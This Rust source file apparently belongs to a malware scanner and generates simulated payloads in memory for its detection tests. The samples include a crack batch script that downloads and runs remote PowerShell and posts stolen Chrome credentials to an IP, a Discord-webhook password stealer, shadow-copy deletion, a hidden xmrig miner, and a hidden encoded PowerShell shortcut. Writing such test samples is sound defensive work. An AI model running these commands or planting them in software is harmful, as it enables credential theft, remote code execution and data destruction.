//! In-memory simulated payloads used by `zray test-verdicts` and the
//! engine's unit tests. Everything here is generated at runtime — nothing is
//! read from disk and no fixture files are shipped.

use crate::signatures::EICAR;

/// Write a little-endian u16 into `buf` at `off`.
fn put_u16(buf: &mut [u8], off: usize, v: u16) {
    buf[off..off + 2].copy_from_slice(&v.to_le_bytes());
}

/// Write a little-endian u32 into `buf` at `off`.
fn put_u32(buf: &mut [u8], off: usize, v: u32) {
    buf[off..off + 4].copy_from_slice(&v.to_le_bytes());
}

/// Write a little-endian u64 into `buf` at `off`.
fn put_u64(buf: &mut [u8], off: usize, v: u64) {
    buf[off..off + 8].copy_from_slice(&v.to_le_bytes());
}

/// Build a structurally valid, immediately-returning PE32+ (x86_64) executable
/// in memory whose `.text` section carries the supplied marker strings.
///
/// Layout:
/// * `0x00` DOS header (`MZ`, `e_lfanew = 0x80`)
/// * `0x80` PE signature + COFF header (1 section, 0xF0-byte optional header)
/// * `0x98` PE32+ optional header (16 empty data directories)
/// * `0x188` `.text` section header
/// * `0x200` `.text` raw data: `ret` instruction followed by markers
pub fn minimal_pe64(markers: &[&str]) -> Vec<u8> {
    let mut pe = vec![0u8; 0x400];

    // --- DOS header -------------------------------------------------------
    pe[0] = b'M';
    pe[1] = b'Z';
    put_u32(&mut pe, 0x3C, 0x80); // e_lfanew

    // --- PE signature + COFF header --------------------------------------
    pe[0x80..0x84].copy_from_slice(b"PE\0\0");
    put_u16(&mut pe, 0x84, 0x8664); // Machine: AMD64
    put_u16(&mut pe, 0x86, 1); // NumberOfSections
    put_u32(&mut pe, 0x88, 0); // TimeDateStamp
    put_u32(&mut pe, 0x8C, 0); // PointerToSymbolTable
    put_u32(&mut pe, 0x90, 0); // NumberOfSymbols
    put_u16(&mut pe, 0x94, 0xF0); // SizeOfOptionalHeader
    put_u16(&mut pe, 0x96, 0x0022); // EXECUTABLE_IMAGE | LARGE_ADDRESS_AWARE

    // --- PE32+ optional header (starts at 0x98) ---------------------------
    let oh = 0x98;
    put_u16(&mut pe, oh + 0, 0x20B); // Magic: PE32+
    pe[oh + 2] = 14; // MajorLinkerVersion
    pe[oh + 3] = 0; // MinorLinkerVersion
    put_u32(&mut pe, oh + 4, 0x200); // SizeOfCode
    put_u32(&mut pe, oh + 8, 0); // SizeOfInitializedData
    put_u32(&mut pe, oh + 12, 0); // SizeOfUninitializedData
    put_u32(&mut pe, oh + 16, 0x1000); // AddressOfEntryPoint
    put_u32(&mut pe, oh + 20, 0x1000); // BaseOfCode
    put_u64(&mut pe, oh + 24, 0x0000_0001_4000_0000); // ImageBase
    put_u32(&mut pe, oh + 32, 0x1000); // SectionAlignment
    put_u32(&mut pe, oh + 36, 0x200); // FileAlignment
    put_u16(&mut pe, oh + 40, 6); // MajorOperatingSystemVersion
    put_u16(&mut pe, oh + 42, 0); // MinorOperatingSystemVersion
    put_u16(&mut pe, oh + 44, 0); // MajorImageVersion
    put_u16(&mut pe, oh + 46, 0); // MinorImageVersion
    put_u16(&mut pe, oh + 48, 6); // MajorSubsystemVersion
    put_u16(&mut pe, oh + 50, 0); // MinorSubsystemVersion
    put_u32(&mut pe, oh + 52, 0); // Win32VersionValue
    put_u32(&mut pe, oh + 56, 0x2000); // SizeOfImage
    put_u32(&mut pe, oh + 60, 0x200); // SizeOfHeaders
    put_u32(&mut pe, oh + 64, 0); // CheckSum
    put_u16(&mut pe, oh + 68, 3); // Subsystem: CONSOLE
    put_u16(&mut pe, oh + 70, 0x8160); // DllCharacteristics
    put_u64(&mut pe, oh + 72, 0x10_0000); // SizeOfStackReserve
    put_u64(&mut pe, oh + 80, 0x1000); // SizeOfStackCommit
    put_u64(&mut pe, oh + 88, 0x10_0000); // SizeOfHeapReserve
    put_u64(&mut pe, oh + 96, 0x1000); // SizeOfHeapCommit
    put_u32(&mut pe, oh + 104, 0); // LoaderFlags
    put_u32(&mut pe, oh + 108, 16); // NumberOfRvaAndSizes
                                    // 16 data directories at oh+112 .. oh+240 are already zero (no imports,
                                    // no Authenticode certificate table — intentionally unsigned).

    // --- .text section header (0x188) ------------------------------------
    let sh = oh + 0xF0; // 0x188
    pe[sh..sh + 8].copy_from_slice(b".text\0\0\0");
    put_u32(&mut pe, sh + 8, 0x200); // VirtualSize
    put_u32(&mut pe, sh + 12, 0x1000); // VirtualAddress
    put_u32(&mut pe, sh + 16, 0x200); // SizeOfRawData
    put_u32(&mut pe, sh + 20, 0x200); // PointerToRawData
    put_u32(&mut pe, sh + 36, 0x6000_0020); // CODE | EXECUTE | READ

    // --- .text raw content (0x200) ---------------------------------------
    let text = 0x200;
    pe[text] = 0xC3; // `ret` — entry point returns immediately
    let mut cursor = text + 1;
    for marker in markers {
        let bytes = marker.as_bytes();
        if cursor + bytes.len() + 1 < text + 0x200 {
            pe[cursor..cursor + bytes.len()].copy_from_slice(bytes);
            cursor += bytes.len();
            pe[cursor] = 0;
            cursor += 1;
        }
    }

    pe
}

/// Profile 1 — unsigned Rust open-source binary.
pub fn sim_open_source_binary() -> Vec<u8> {
    minimal_pe64(&[
        "rust_eh_personality",
        "rust_begin_unwind",
        "core::panicking",
        "/rustc/9bc8e0c6d1b2f4d2e9c3a905f1a8f0d9c7a1b2c3/library/std/src/panicking.rs",
        "Hello from ZRay open-source test binary!",
    ])
}

/// Profile 2 — unlicensed app / patcher / KMS activator (no theft, no backdoor).
pub fn sim_unlicensed_patcher() -> Vec<u8> {
    br#"@echo off
rem Unlicensed activator: Steam API hook + KMS38 emulator + hosts redirect
echo Applying local license patch...
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SoftwareProtectionPlatform" /v KeyManagementServiceName /t REG_SZ /d "127.0.0.1" /f
echo 127.0.0.1 msdl.windows.com>> C:\Windows\System32\drivers\etc\hosts
rundll32 steam_api.dll,SteamAPI_Init
MinHook: DetourTransactionBegin local byte patch applied
KMSpico emulation complete - kms38 / vlmcsd online kms ready
"#
    .to_vec()
}

/// Profile 3 — system & registry optimizer / tweaker (no malicious behavior).
pub fn sim_registry_optimizer() -> Vec<u8> {
    br#"# Windows telemetry & performance optimizer
Set-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\DataCollection" -Name AllowTelemetry -Value 0
Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" -Name DiagnosticData 0
bcdedit /set disabledynamictick yes
powercfg -setactive SCHEME_MIN
sc.exe config DiagTrack start= disabled
[Kernel32]::EmptyWorkingSet([IntPtr]::MinusOne)
del /f /s /q %TEMP%\*
"#
    .to_vec()
}

/// Trojanized crack — Profile 2 surface with a hidden Profile 4 stealer.
pub fn sim_trojanized_crack() -> Vec<u8> {
    br#"@echo off
rem "Game crack" loader: Steam API bypass + license activator
rundll32 steam_api64.dll,SteamAPI_Init
MinHook DetourTransactionBegin local byte patch
KMSpico kms38 activator ready
rem --- hidden payload ---
powershell -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://185.199.108.153/loader.ps1')"
powershell -Command "$db=Join-Path $env:LOCALAPPDATA 'Google\Chrome\User Data\Default\Login Data'; [Security.Cryptography.ProtectedData]::Unprotect([IO.File]::ReadAllBytes($db),0,'CurrentUser') | %{ CryptUnprotectData }"
curl -s -X POST http://185.199.108.153/collect --data-binary @%TEMP%\tokens
"#
    .to_vec()
}

/// The industry-standard EICAR antivirus test string.
pub fn sim_eicar() -> Vec<u8> {
    EICAR.to_vec()
}

/// Profile 4b — ransomware behavior chain.
pub fn sim_ransomware() -> Vec<u8> {
    br#"# Ransomware simulation payload
vssadmin delete shadows /all /quiet
wmic shadowcopy delete
BCryptEncrypt mass-encryption loop started over all fixed drives
HOW_TO_DECRYPT.txt dropped: YOUR_FILES_HAVE_BEN_ENCRYPTED
"#
    .to_vec()
}

/// Profile 4d — hidden cryptominer.
pub fn sim_cryptominer() -> Vec<u8> {
    br#"@echo off
start /min xmrig.exe --url=stratum+tcp://xmr.pool.example:3333 --user=WALLET --pass=x --cpu-priority=5
timeout /t 3600 /nobreak >nul
"#
    .to_vec()
}

/// Completely benign content — must classify as `Clean`.
pub fn sim_benign_text() -> Vec<u8> {
    b"Hello! This is a plain text document with no executable content.\n\
      It contains no scripts, no binaries, no registry edits and no network calls.\n"
        .to_vec()
}

// ---------------------------------------------------------------------------
// Phase 2 payloads: archives, LNK bombs, webhook stealers
// ---------------------------------------------------------------------------

/// Case 9 — ZIP bundle: an unlicensed patcher next to a hidden trojanized
/// "updater" (browser credential stealer with an embedded Discord webhook).
pub fn sim_zip_bundle() -> Vec<u8> {
    let patcher: &[u8] = b"@echo off\r\n        REM game unlocker\r\n        steam_api.dll hook loaded (SteamAPI_Init)\r\n        KMSpico / kms38 / vlmcsd emulator - slmgr /ipk KMS38\r\n        hosts redirect 127.0.0.1 store.steampowered.com\r\n";
    let trojan = minimal_pe64(&[
        "Login Data",
        "Local State",
        "CryptUnprotectData",
        "discord.com/api/webhooks/109938475621384756/abcdefSECRETTOKEN",
        "WinHttpConnect",
        "wallet.dat",
    ]);
    crate::archive::build_zip_store(&[
        ("crack/patcher.bat", patcher),
        ("updater.exe", trojan.as_slice()),
    ])
}

/// Case 10 — honest-header zip bomb (200 MB declared from ~1 KB).
pub fn sim_zip_bomb() -> Vec<u8> {
    crate::archive::build_zip_bomb()
}

/// Case 11 — `.lnk` shortcut bomb hiding a hidden PowerShell downloader
/// (pair with an RLO-spoofed file name for the full detector set).
pub fn sim_lnk_bomb() -> Vec<u8> {
    crate::lnk::build_lnk(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "-NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
    )
}

/// Case 12 — Discord webhook password stealer (script): credential access
/// + plain-text exfiltration endpoint.
pub fn sim_webhook_stealer() -> Vec<u8> {
    br#"
# "update helper" - reads browser passwords and posts them out
$login = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data"
$state = "$env:LOCALAPPDATA\Google\Chrome\User Data\Local State"
$dpapi = "CryptUnprotectData"
$hook = "https://discord.com/api/webhooks/109938475621384756/SECRETTOKEN"
$wc = New-Object System.Net.WebClient
$wc.UploadData($hook, [Text.Encoding]::UTF8, (Get-Content $login -Raw))
"#
    .to_vec()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::pe::{analyze_pe, looks_like_pe, shannon_entropy};
    use std::path::PathBuf;

    #[test]
    fn minimal_pe_is_parseable() {
        let bytes = sim_open_source_binary();
        assert!(looks_like_pe(&bytes));
        let dec = analyze_pe(&bytes).expect("goblin must parse the synthetic PE");
        assert!(dec.metadata.is_64bit);
        assert!(!dec.metadata.is_dll);
        assert_eq!(dec.metadata.sections.len(), 1);
        assert!(!dec.metadata.authenticode_signed);
        assert!(dec.metadata.entry_point > 0);
    }

    #[test]
    fn entropy_bounds() {
        assert_eq!(shannon_entropy(b""), 0.0);
        assert_eq!(shannon_entropy(b"aaaa"), 0.0);
        // 256 distinct bytes => exactly 8 bits
        let all: Vec<u8> = (0..=255u8).collect();
        assert!((shannon_entropy(&all) - 8.0).abs() < 1e-9);
    }

    #[test]
    fn payload_generators_nonempty() {
        for payload in [
            sim_open_source_binary(),
            sim_unlicensed_patcher(),
            sim_registry_optimizer(),
            sim_trojanized_crack(),
            sim_eicar(),
            sim_ransomware(),
            sim_cryptominer(),
            sim_benign_text(),
        ] {
            assert!(!payload.is_empty());
        }
    }

    #[test]
    fn zip_bundle_has_mixed_entry_verdicts() {
        use crate::report::ThreatVerdict;
        let zip = sim_zip_bundle();
        let report = crate::scan_bytes(Some(PathBuf::from("bundle.zip")), &zip);
        assert_eq!(report.verdict, ThreatVerdict::MaliciousThreat);
        let arc = report.archive_metadata.expect("archive metadata");
        assert_eq!(arc.entries.len(), 2);
        let patcher = arc
            .entries
            .iter()
            .find(|e| e.name.ends_with("patcher.bat"))
            .unwrap();
        assert_eq!(patcher.verdict, ThreatVerdict::NoticeUnlicensedApp);
        let updater = arc
            .entries
            .iter()
            .find(|e| e.name.ends_with("updater.exe"))
            .unwrap();
        assert_eq!(updater.verdict, ThreatVerdict::MaliciousThreat);
        assert!(report.exact_cause_summary.contains("updater.exe"));
    }

    #[test]
    fn zip_bomb_payload_is_detected() {
        use crate::report::ThreatVerdict;
        let bomb = sim_zip_bomb();
        let report = crate::scan_bytes(Some(PathBuf::from("innocent.zip")), &bomb);
        assert_eq!(report.verdict, ThreatVerdict::MaliciousThreat);
        assert!(report.exact_cause_summary.contains("Decompression Bomb"));
        assert!(report.archive_metadata.expect("meta").bomb_detected);
    }

    #[test]
    fn lnk_bomb_with_rlo_name_is_threat() {
        use crate::report::ThreatVerdict;
        let lnk = sim_lnk_bomb();
        let spoofed = PathBuf::from("invoice\u{202E}fdp.lnk");
        let report = crate::scan_bytes(Some(spoofed), &lnk);
        assert_eq!(report.verdict, ThreatVerdict::MaliciousThreat);
        assert!(report.exact_cause_summary.contains("shortcut"));
        let labels = report.detected_behaviors.join(" | ");
        assert!(labels.contains("Right-to-Left Override"), "got: {labels}");
        assert!(
            labels.contains(".lnk") || labels.contains("Shortcut"),
            "got: {labels}"
        );
    }

    #[test]
    fn webhook_stealer_is_threat_with_indicator() {
        use crate::report::ThreatVerdict;
        let payload = sim_webhook_stealer();
        let report = crate::scan_bytes(Some(PathBuf::from("update.ps1")), &payload);
        assert_eq!(report.verdict, ThreatVerdict::MaliciousThreat);
        assert!(
            report
                .exact_cause_summary
                .contains("discord.com/api/webhooks"),
            "cause must print the webhook indicator: {}",
            report.exact_cause_summary
        );
    }

    #[test]
    fn rlo_name_with_pe_content_is_threat() {
        use crate::report::ThreatVerdict;
        let pe = minimal_pe64(&[" innocuous marker"]);
        let report = crate::scan_bytes(Some(PathBuf::from("photo\u{202E}gpj.exe")), &pe);
        assert_eq!(report.verdict, ThreatVerdict::MaliciousThreat);
        assert!(report.exact_cause_summary.contains("Right-to-Left"));
    }

    #[test]
    fn double_extension_with_script_is_threat() {
        use crate::report::ThreatVerdict;
        let script = b"@echo off\r\necho hi\r\n";
        let report = crate::scan_bytes(Some(PathBuf::from("readme.pdf.exe")), script);
        assert_eq!(report.verdict, ThreatVerdict::MaliciousThreat);
        assert!(report.exact_cause_summary.contains("double extension"));
    }

    #[test]
    fn benign_rar_like_and_plain_files_stay_clean() {
        let report = crate::scan_bytes(Some(PathBuf::from("notes.txt")), b"just some notes");
        assert!(report.verdict.is_safe());
    }
}
